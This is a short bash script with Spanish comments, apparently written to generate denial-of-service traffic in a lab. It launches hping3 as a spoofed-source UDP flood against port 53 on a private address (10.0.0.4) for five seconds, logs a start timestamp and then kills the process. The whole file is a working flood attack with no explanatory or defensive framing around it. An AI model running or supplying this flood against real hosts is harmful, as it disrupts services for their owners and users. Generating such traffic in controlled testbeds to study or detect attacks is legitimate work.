#!/bin/bash

# Uso: ./launch_attack.sh <victim_ip> <port> <duration_sec>

VICTIM_IP="10.0.0.4"
PORT="53"
DURATION="5"

echo "Inicio ataque:"
date +%s.%N

# Lanzar hping3 en background
hping3 --udp --flood --rand-source -p "$PORT" "$VICTIM_IP" >/dev/null 2>&1 &

HPID=$!
echo "HPID=$HPID"
# Mantenerlo DURATION segundos
sleep "$DURATION"

# Parar el flood
kill "$HPID" 2>/dev/null